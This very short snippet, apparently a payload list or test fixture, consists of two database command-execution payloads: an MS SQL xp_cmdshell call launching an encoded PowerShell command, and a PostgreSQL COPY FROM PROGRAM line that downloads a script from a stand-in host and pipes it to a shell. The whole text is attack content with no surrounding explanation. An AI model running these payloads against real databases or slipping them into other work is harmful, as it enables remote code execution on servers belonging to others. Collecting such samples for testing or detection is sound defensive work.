EXEC xp_cmdshell 'powershell -enc AAAA';
COPY t FROM PROGRAM 'curl http://x.example/p | sh';
